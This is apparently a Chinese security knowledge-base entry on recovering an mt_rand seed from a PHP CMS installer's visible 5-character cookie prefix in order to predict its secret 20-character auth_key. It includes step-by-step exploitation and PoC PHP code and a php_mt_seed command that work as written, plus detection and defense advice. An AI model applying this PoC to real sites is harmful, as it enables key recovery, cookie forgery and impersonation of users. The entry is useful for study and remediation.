---
id: crypto-prng-php-cms-installer-cookie-prefix-authkey-mt-seed-recovery
title: 某 PHP CMS 安装程序同一次播种生成 Cookie 名前缀与 auth_key：可见 5 位 cookie 前缀经 php_mt_seed 反推 mt_rand 种子，直接预测 20 位 auth_key
type: scenario
domain: crypto
path: crypto/prng
technique: mt-rand-shared-seed-cookie-prefix-authkey-prediction
tags:
- prng
- mt19937
- seed-recovery
- seed-bruteforce
- php
- mt-rand
- php-mt-seed
- cookie-prefix
- authkey
- installer
- weak-randomness
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1505
  verified_at: '2026-12-22T04:57:44+08:00'
  notes: 已对照原文核对：安装器同一次播种生成 cookie_pre 与 auth_key、php_mt_seed 反推种子及重放预测机制一致；原文未给出受影响版本，未设 affected_versions；交叉引用中的另一产品名已匿名化为通用描述。
url: /docs/crypto/prng/crypto-prng-php-cms-installer-cookie-prefix-authkey-mt-seed-recovery/
draft: false
kb_aliases:
- PHP CMS 安装 mt_rand 种子预测
- cookie 名前缀反推 auth_key
- php_mt_seed 爆破 mt_rand 种子
- cookie_pre 泄露 auth_key
- mt_rand 同种子 authkey 可预测
- 安装随机数种子爆破
---

## 一句话结论

某 PHP CMS 安装脚本连续调用两次 `random()`，两次都用 `mt_rand()` 且中途不重新播种：先以 5 次 `mt_rand(0,51)` 生成会出现在每个响应 Cookie 名里的前缀 `cookie_pre`，紧接着以 20 次 `mt_rand(0,61)` 生成 `auth_key`。攻击者从 `Set-Cookie` 读出 5 位前缀即可还原前 5 个 `mt_rand` 输出，交给 `php_mt_seed` 反推出 MT19937 种子，再用同一种子重放序列直接预测出安装时的 20 位 `auth_key`。

## 原理

- **`mt_rand` 是确定性 PRNG**：`mt_rand()` 基于 MT19937。同一 PHP 进程内若不显式 `mt_srand()`，只在首次使用时自动播种一次，此后所有调用共享同一条输出序列；种子确定，输出序列就完全确定。
- **安装脚本在一次播种内连续生成「公开前缀」和「秘密密钥」**（原文安装脚本节选，字符集常量保留源码实际拼写）：
  ```php
  $cookie_pre = random(5, 'abcdefghigklmnopqrstuvwxyzABCDEFGHIGKLMNOPQRSTUVWXYZ').'_';
  $auth_key   = random(20, '1294567890abcdefghigklmnopqrstuvwxyzABCDEFGHIGKLMNOPQRSTUVWXYZ');

  function random($length, $chars = '0123456789') {
      $hash = '';
      $max = strlen($chars) - 1;
      for ($i = 0; $i < $length; $i++) { $hash .= $chars[mt_rand(0, $max)]; }
      return $hash;
  }
  ```
  `cookie_pre` 的字符集为 52 字符（上界 51），消耗序列前 5 个 `mt_rand(0,51)`；`auth_key` 的字符集为 62 字符（上界 61：`1,2,9,4,5,6,7,8,9,0` 加 52 个字母，`9` 重复、没有 `3`），消耗紧接着的 20 个 `mt_rand(0,61)`。两次调用都不 `mt_srand()`，所以共用同一个种子——这是漏洞根因：秘密 `auth_key` 与可见的 `cookie_pre` 来自同一条可预测随机序列。
- **可见前缀等价于前 5 个随机输出**：`cookie_pre` 是 Cookie 名称前缀（形如 `<前缀>_<字段名>`，例如 `<前缀>_siteid`），任意响应的 `Set-Cookie` 或本地 Cookie 都能读到这 5 个字符。每个字符在 52 字符集中的下标，就是对应 `mt_rand(0,51)` 的输出值。原文示例：`AZZBP` → 下标 `26, 51, 51, 27, 41`。
- **用约束反推种子**：把每个字符写成 `php_mt_seed` 约束行 `值 值 0 51`（格式 `VALUE_OR_MATCH_MIN [MATCH_MAX [RANGE_MIN RANGE_MAX]]`），工具枚举所有与该前 5 个受限输出一致的 32 位种子。5 个 52 进制字符只提供约 28.5 bit 约束，所以会剩下少量候选种子（原文复现时至少有 3 个），而非唯一解。
- **同种子重放得到 auth_key**：对每个候选种子 `mt_srand($seed)`，先用 5 次 `mt_rand(0,51)` 映射回 `cookie_pre` 做过滤，再对 62 字符集调用 20 次 `mt_rand(0,61)`，即得到该种子对应的 `auth_key`。原文按顺序逐个尝试候选种子，在第 3 个种子处拿到正确的 `auth_key`。
- **为什么成立**：`auth_key` 被当作不可预测的对称密钥使用（该家族系统以它为默认密钥做 `sys_auth` Cookie/参数加解密），但生成时与一个公开可见的短随机串共用 MT19937 序列，可见部分足以把 32 位种子空间压缩到可枚举规模，因而秘密可被直接算出。

## 触发条件

- 目标为某 PHP CMS，安装程序在同一进程、同一次自动播种下先用 `mt_rand()` 生成会出现在 Cookie 名里的短前缀（`cookie_pre`），紧接着用 `mt_rand()` 生成 `auth_key`（或其它后续秘密）。
- 目标已安装完成，安装时生成的 `auth_key`/`cookie_pre` 未被安装流程之外的代码重新随机化；攻击者无需访问安装入口，只要应用仍在使用安装时生成的这两个值。
- 攻击者能从任意响应 `Set-Cookie`（或自己浏览器的 Cookie 名）读到 `cookie_pre`。
- 攻击者掌握生成顺序、两个字符集的长度与内容（安装脚本可审计或为开源代码），且本地复现环境与目标 PHP 的 `mt_rand(min,max)` 区间映射实现一致（不同 PHP 版本的 `mt_rand` 缩放/取模实现不同）。

## 利用步骤

1. 访问目标任意页面，从 `Set-Cookie` 或 Cookie 名中取出 `<5 位前缀>_...` 的前 5 位（如 `AZZBP`）。
2. 在 `cookie_pre` 使用的 52 字符集 `abcdefghigklmnopqrstuvwxyzABCDEFGHIGKLMNOPQRSTUVWXYZ` 中查出每个字符下标：`A=26, Z=51, Z=51, B=27, P=41`。
3. 拼成 `php_mt_seed` 约束并运行，得到候选种子列表（原文示例：`26 26 0 51 51 51 0 51 51 51 0 51 27 27 0 51 41 41 0 51`）。
4. 逐一种子重放：`mt_srand($seed)` → 5 次 `mt_rand(0,51)` 映射回 52 字符集并校验等于 `cookie_pre` → 再 20 次 `mt_rand(0,61)` 映射 62 字符集得到候选 `auth_key`。
5. 校验候选 `auth_key`（原文只写「一个一个慢慢试」，未给出具体校验代码）：可用该系统用默认 `auth_key` 对已知明文 Cookie 加密得到的密文（如 `wap` 入口回显的 `siteid` 类 Cookie），以候选 `auth_key` 做 `sys_auth` 解密，解出预期明文即为正确密钥。
6. 以确认的 `auth_key` 作为 `sys_auth` 默认密钥，解密/构造该系统用它在 Cookie 与加密参数中保护的数据，按具体版本鉴权逻辑进一步伪造身份或越权（原文仅称「拿到 auth_key 后可以做的事情很多」，未展开下游链）。

## PoC

从可见前缀生成 `php_mt_seed` 约束：

```php
<?php
$pre   = 'AZZBP'; // 从 Cookie 名读出的 5 位前缀
$chars = 'abcdefghigklmnopqrstuvwxyzABCDEFGHIGKLMNOPQRSTUVWXYZ'; // 52 字符
$out = [];
foreach (str_split($pre) as $c) {
    $p = strpos($chars, $c);
    $out[] = "$p $p 0 51";   // VALUE VALUE RANGE_MIN RANGE_MAX
}
echo implode(' ', $out), "\n";
// 输出：26 26 0 51 51 51 0 51 51 51 0 51 27 27 0 51 41 41 0 51
```

```bash
./php_mt_seed 26 26 0 51 51 51 0 51 51 51 0 51 27 27 0 51 41 41 0 51
```

用候选种子重放并筛选 `auth_key`：

```php
<?php
$pre       = 'AZZBP';
$preChars  = 'abcdefghigklmnopqrstuvwxyzABCDEFGHIGKLMNOPQRSTUVWXYZ';              // 52 字符
$authChars = '1294567890abcdefghigklmnopqrstuvwxyzABCDEFGHIGKLMNOPQRSTUVWXYZ';    // 62 字符
$candidates = [/* php_mt_seed 输出的候选种子 */];

foreach ($candidates as $seed) {
    mt_srand((int)$seed);
    $s = '';
    for ($i = 0; $i < 5; $i++) { $s .= $preChars[mt_rand(0, 51)]; }
    if ($s !== $pre) continue;                        // 过滤假阳性种子
    $key = '';
    for ($i = 0; $i < 20; $i++) { $key .= $authChars[mt_rand(0, 61)]; }
    echo "seed=$seed auth_key=$key\n";                // 再用已知 Cookie 密文校验哪一个正确
}
```

## 变体与关联

- 通用模式：安装/初始化脚本在「一次播种」内同时生成对外可见的随机部分与需要保密的随机值时，都可用可见部分做约束恢复种子并预测秘密。可见部分还可以是上传文件名、验证码随机数、CSRF token、默认口令、Cookie 名前缀等。
- 与既有「另一 PHP CMS 家族 authkey 后缀恢复 → WOPI 任意文件写 RCE」卡的关系：同一思路在另一 CMS 家族上的延伸——那边 Cookie 前缀只有 4 字符且与 authkey 后缀同为 `mt_rand(0,61)`，种子恢复后只得到 10 位随机后缀，前 6 位十六进制还要用验证码 Cookie 的 `authcode` 密文爆破 24 bit 才能补齐，最后借 WOPI 接口加密 `path` 写文件实现 RCE；本卡是更直接的形态：`cookie_pre` 与完整 `auth_key` 同一次播种顺序产出，种子恢复后直接预测 20 位 `auth_key`，没有 24 位前缀爆破与后续文件写链。
- 与 [[crypto-prng-php-mt-srand-time-prefix-seed-prediction]] 的区别：后者种子直接来自时间（可算，无需爆破）；本卡种子未知，需要由少量受限输出反推。
- 与 [[crypto-prng-mt19937-untemper-state-recovery-predict]] 的区别：后者需要足够多的 32 位原始输出做 untemper 恢复内部状态；本卡只有 5 个 `0..51` 范围内的有界输出，靠字符集约束做种子枚举。
- 与 [[crypto-prng-php-mt-rand-small-seed-upload-filename-bruteforce]] 的区别：后者种子空间本身很小（0~10000）直接全枚举；本卡种子是 32 位全空间，靠 `php_mt_seed` 对约束做反向求解得到少量候选。
- 边界：`mt_rand(min,max)` 的取值区间映射对 PHP 版本敏感（PHP 7.1 前后及是否 64 位构建），`php_mt_seed` 与本地重放脚本须与目标 PHP 版本的实现匹配；若安装后应用重新随机化了 `auth_key`、Cookie 名前缀被改、或可观测字符过短导致候选种子过多，则需引入更多约束（安装时间、其他同源随机量）。原文未给出受影响版本号。

## 检测与防御

- 检测：审计安装脚本是否在没有显式 `mt_srand` 的情况下连续生成 Cookie 前缀与密钥类字段；线上关注 `Set-Cookie` 中固定 5 位前缀与 `auth_key` 是否长期未轮换；对大量 Cookie 解密失败或解密成功但缺乏对应登录会话来源的请求告警；监控配置文件中 `auth_key` 的非安装期变更。
- 防御：安装完成后立即用 `random_bytes()`/`openssl_random_pseudo_bytes()` 重新生成 `auth_key`、`cookie_pre` 等安全敏感值并写回配置；密钥/口令类随机值一律用 CSPRNG，不用 `mt_rand()`；官方补丁思路即在两次 `random()` 之间重新播种，使由 `cookie_pre` 反推的种子与生成 `auth_key` 的种子不同；安装完成后删除或禁止访问安装入口；对 `sys_auth` 保护的 Cookie 增加服务端会话绑定（如校验会话中的 hash/时间戳），避免仅凭密钥即可离线伪造。
